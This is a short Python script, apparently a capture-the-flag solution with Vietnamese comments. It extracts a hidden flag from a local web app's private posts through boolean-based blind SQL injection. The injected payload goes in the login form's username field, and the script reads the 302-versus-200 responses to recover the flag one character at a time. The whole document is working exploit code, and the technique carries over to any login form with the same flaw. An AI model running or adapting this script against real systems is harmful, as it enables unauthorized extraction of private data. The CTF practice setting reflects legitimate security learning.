import requests
import string

URL = "http://127.0.0.1:8080"
alphabet = string.ascii_letters + string.digits + "{}_-!"
flag = "RS{"

print("[*] Đang dò tìm Flag 1 qua SQL Injection...")

while not flag.endswith("}"):
    for char in alphabet:
        test_flag = flag + char
        # Payload: Nếu nội dung post private bắt đầu bằng test_flag, login sẽ "thành công" (redirect 302)
        payload = f"admin' AND (SELECT 1 FROM posts WHERE is_private=1 AND content LIKE '{test_flag}%')--"
        
        r = requests.post(f"{URL}/api/login", data={
            "username": payload, 
            "password": "any"
        }, allow_redirects=False)
        
        # Nếu đúng, server sẽ redirect (302), nếu sai sẽ trả về trang login (200) kèm lỗi
        if r.status_code == 302:
            flag += char
            print(f"[+] Tìm thấy: {flag}")
            break
    else:
        print("[-] Kết thúc hoặc lỗi.")
        break